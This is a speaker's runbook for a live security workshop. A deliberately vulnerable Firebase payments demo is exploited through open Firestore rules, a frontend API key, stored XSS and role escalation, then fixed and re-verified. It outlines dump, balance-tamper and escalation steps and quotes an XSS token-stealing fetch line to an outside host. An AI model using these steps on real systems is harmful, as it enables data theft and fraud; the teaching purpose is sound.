# Stage runbook

Shape: break everything first, then fix everything, then prove it. Built for a 60-minute slot.

Five labs, all equal:

| Part | Time | What happens |
|------|------|--------------|
| 0. Setup on screen | 3 min | Open the homepage, sign in as guest, show the dashboard |
| Lab 1. Open Firestore rules | 10 min | Dump every customer, tamper a balance (Burp/curl, no login) |
| Lab 2. Gemini key in frontend | 8 min | Key out of config.js, spent from Burp Repeater / a terminal |
| Lab 3. Stored XSS in tickets | 7 min | File a ticket with a payload; it fires in the staff queue |
| Lab 4. World-readable secrets | 4 min | One GET dumps the internal `app_config` collection |
| Lab 5. Self-service admin | 5 min | PATCH your own `role` to admin; the staff panel opens |
| B. Fix everything | 15 min | Rules (fixes 1, 4, 5 at once), output encoding, AI Logic + App Check, rotate key |
| C. Prove it | 4 min | `05-verify-fixed.sh` all BLOCKED |
| D. Checklist | 3 min | QR to CHECKLIST.md |

Labs 1, 4 and 5 all stem from one root cause: open Firestore rules. Lab 3 (XSS) uses untrusted ticket content; Lab 2 is a leaked credential.

Each exploit is just HTTP. The `attacks/*.sh` scripts are curl wrappers; **Burp Repeater sends the exact same requests** and reads better for a security audience. Use whichever you like — the "200 → 403" flip in Repeater after the fix is the strongest proof.

## Running this for a room (~300 people)

The room joins the dangerous-looking part without taking anything down.

**What the room does (read-only, no login):** the `users` dump (Lab 1), the `app_config` secrets dump (Lab 4), and reading the Gemini key out of `config.js` (Lab 2). All unauthenticated GETs. ATTENDEES.md only ever asks them to read.

**What stays on stage (presenter only):** the balance tamper, the admin escalation, the XSS ticket (all writes), and spending the Gemini key.

- The Gemini free tier cannot serve 300 callers. The room *finds* the key; you *spend* it once on screen. When the bait key's quota dies, say so: "that is 300 of you sharing one key" is the lesson, not a failure.
- Writes to the open database are shared. If the room writes, everyone's demo moves under them. Keep writes on stage; reset when you need to.

**Firestore Spark budget.** Free tier is 50,000 reads, 20,000 writes and 20,000 deletes per day, 1 GiB stored. The read-only path is tiny: the `users` dump lists 5 docs = 5 reads. At ~15 reads per attendee that is ~4,500 reads for 300 people, roughly a tenth of the cap. It holds as long as the collections stay small and nobody is instructed to write.

The one thing that blows the budget is write amplification: if someone scripts thousands of junk docs into `users`, every later dump reads all of them. Watch the Firestore usage graph. If a collection is bloated, purge and re-seed (below). Quotas reset at midnight Pacific; the hard fallback is a spare Firebase project (also free): swap `PROJECT_ID` in `lab.env` and both `config.js` files, re-seed, re-deploy.

**Reset is one command.** With `attacks/lab.env` filled in, you need no env vars:

```bash
node seed/seed.mjs            # quick restore: puts the 5 known users and 4 tickets back
RESET=1 node seed/seed.mjs    # full clean: delete every users/ and tickets/ doc first, then seed
```

Use the plain form if someone just moved a balance. Use `RESET=1` between runs or if the room injected junk or bloated a collection.

## Before you walk on

- [ ] `vulnerable/` deployed, seed re-run, guest balance back to NGN 5,000
- [ ] Bait key tested in the last hour, two spare keys ready in AI Studio
- [ ] Burp open (or a terminal with `curl` + `jq`), `attacks/lab.env` filled
- [ ] `fixed/` config filled in and tested the night before
- [ ] Terminal/Burp font huge, browser logged in to Firebase Console
- [ ] QR codes ready: homepage URL and ATTENDEES.md

## Part 0: the app

Open `https://<project>.web.app`. It is a polished QuickPay marketing homepage. Click **Sign in** (the app lives at `/portal.html`) and log in as `guest@quickpay.test`. Opening line: "Looks like a real product. Let's see what the login is actually protecting."

## Lab 1: open Firestore rules

**Recon (so the URL is earned).** DevTools > Sources (or Burp): `config.js` gives the `projectId`; `app.js` calls `collection(db, "users")` and `"tickets"`. The Firestore REST URL is public: `firestore.googleapis.com/v1/projects/<id>/databases/(default)/documents/<collection>`. You assembled it from their own code.

**Exploit (no login):**

```bash
./attacks/01-dump-firestore.sh
```

Names, phones, account numbers, balances. Then the write side:

```bash
./attacks/02-tamper-balance.sh 10000000
```

Refresh the portal as guest: NGN 10,000,000. (In Burp: GET the collection in Repeater, then change it to a PATCH with `?updateMask.fieldPaths=balance` and a JSON body.)

**Room (read-only):** attendees paste the console snippet from ATTENDEES.md. The tamper stays on stage.

**Show the cause:** Firebase Console > Firestore > Rules: `allow read, write: if true;`. The console's "test mode" is the same rule with a 30-day expiry, and people ship it.

## Lab 2: Gemini key in frontend JS

**Find it.** DevTools > Sources > `config.js`, or `curl -s $SITE/config.js | grep GEMINI`. In Burp: use the General-help chat once; the `POST generativelanguage.googleapis.com/...` request carries `x-goog-api-key` in plain sight.

Say: "The Firebase apiKey above it is fine to be public, it just names the project. This one is a credential. Whoever loads the page can spend your quota."

**Exploit:**

```bash
./attacks/03-steal-gemini-key.sh
```

Or send that captured request to Repeater, change the prompt, resend. Mention: a leaked Google key ran up over $80,000 in about two days in early 2026; Google now adds leaked-key blocking. If the key auto-blocks mid-demo, that is a live example. Swap a spare.

## Lab 3: stored XSS in support tickets

The app renders ticket bodies as HTML. A ticket is attacker-controlled text.

```bash
./attacks/08-xss-ticket.sh
```

To see it hit staff: sign in as `ops.admin@quickpay.test` (a seeded admin) and open the **ticket queue** in the staff panel, or open the ticket as its owner. The payload fires: the build tag flips to PWNED and an alert pops.

Say: "A customer filed that ticket. It ran in the staff member's session. Data from your own database is still untrusted. On stage this is an alert; in the wild the `onerror` is `fetch('//me/steal?t=' + yourToken)`."

## Lab 4: world-readable secrets

They moved a key out of the frontend... into a Firestore collection the whole internet can read.

```bash
./attacks/06-dump-secrets.sh
```

A payment-processor secret, a webhook signing secret, an internal ops URL, one unauthenticated GET. Say: "Default deny is the only rule that saves you from the collection you forgot about." (All values are fake.)

**Room (read-only):** attendees can run this GET too.

## Lab 5: self-service admin escalation

The portal shows a staff panel only when your user record says `role: admin`. Nothing on the server checks it, and Lab 1's open rules let you write that field yourself.

```bash
./attacks/07-escalate-admin.sh
```

Refresh the portal as guest: the **Staff admin** panel appears with every customer's record and the full ticket queue.

Say: "The UI decided I was staff from a field I control. Authorization in the client is decoration. The server has to decide, from data the server owns."

## Part B: fix everything

### Fix 1: rules (closes Labs 1, 4 and 5 at once)

```bash
cd fixed
firebase deploy --only firestore:rules
```

Walk through `fixed/firestore.rules`: default deny, own record read-only, ticket shape checks, and the **half-fix trap** comment (`uid == userId` on write still lets you set your own balance, so `allow write: if false`). Default deny also closes Lab 4 (`app_config` matches nothing) and `write: if false` closes Lab 5 (you can't set your own `role`). Rerun in Burp or:

```bash
./attacks/01-dump-firestore.sh   # 403
./attacks/06-dump-secrets.sh     # 403
./attacks/07-escalate-admin.sh   # rejected; staff panel gone on refresh
```

Refresh the **old** app: it breaks, because it was built to read the whole collection. "Fixing rules means fixing the queries too." Then `firebase deploy --only hosting`.

### Fix 2: key out of the browser, then rotate it

1. `fixed/public/config.js`: no Gemini key, only a reCAPTCHA site key.
2. `fixed/public/app.js`: App Check first, then `getAI(... useLimitedUseAppCheckTokens: true)`.
3. Console > Security > App Check > APIs: Firebase AI Logic **Enforced**.
4. **Rotate.** AI Studio > delete the bait key. "Removing it from code does nothing. It is already in everyone's Burp history."

### Fix 3: encode output (and the admin panel is gone anyway)

Diff `vulnerable/public/ui.js` vs `fixed/public/ui.js`: the fixed one renders ticket bodies with `textContent`, never `innerHTML`. The XSS ticket is still stored; now it shows as the harmless text `<img src=x onerror=...>`. "The fix is encoding on the way out, not filtering on the way in." The fixed app also has no staff panel: it reads only your own record, so there is nothing to gate on a client field. Defense in depth: a CSP that forbids inline handlers (the lab ships none, because a wrong one breaks reCAPTCHA/AI Logic live).

## Part C: prove it

```bash
./attacks/05-verify-fixed.sh
```

Every line BLOCKED, guest can still read their own record. In Burp: re-send the same Repeater tabs and watch `200` become `403`.

## Part D: checklist

Put CHECKLIST.md on screen with a QR code.

## If something breaks

| Symptom | Fix |
|---------|-----|
| Chat / key call says blocked or invalid | Leaked-key enforcement got it. Swap a spare key, redeploy hosting (`firebase deploy --only hosting`) |
| `quota exceeded` on the bait key | The room did it. Perfect. Say so and move on |
| Fixed chat fails on web.app | reCAPTCHA domain list or App Check secret wrong |
| Seed says 403 | Rules are locked. `cd vulnerable && firebase deploy --only firestore:rules`, then seed |
| Someone wiped or edited the data | `node seed/seed.mjs` to restore. Then point out that they could |
| Dump shows junk / a collection is huge | Someone scripted writes. `RESET=1 node seed/seed.mjs` to purge and re-seed |
| Firestore `RESOURCE_EXHAUSTED` / quota errors | Daily Spark cap hit. Resets midnight Pacific; or swap to a spare project |
| Staff panel does not appear after `07` | You are on the fixed build, or rules are locked. Confirm `role` is `admin` in the dump, then refresh |
| XSS ticket does not fire | You are on the fixed build (good), or the ticket is not in the view you opened. Open the staff queue (as `ops.admin`) or the owner's ticket list |
| XSS alert keeps popping | It fires on every render. Click OK; `node seed/seed.mjs` to reset if it is in the way |
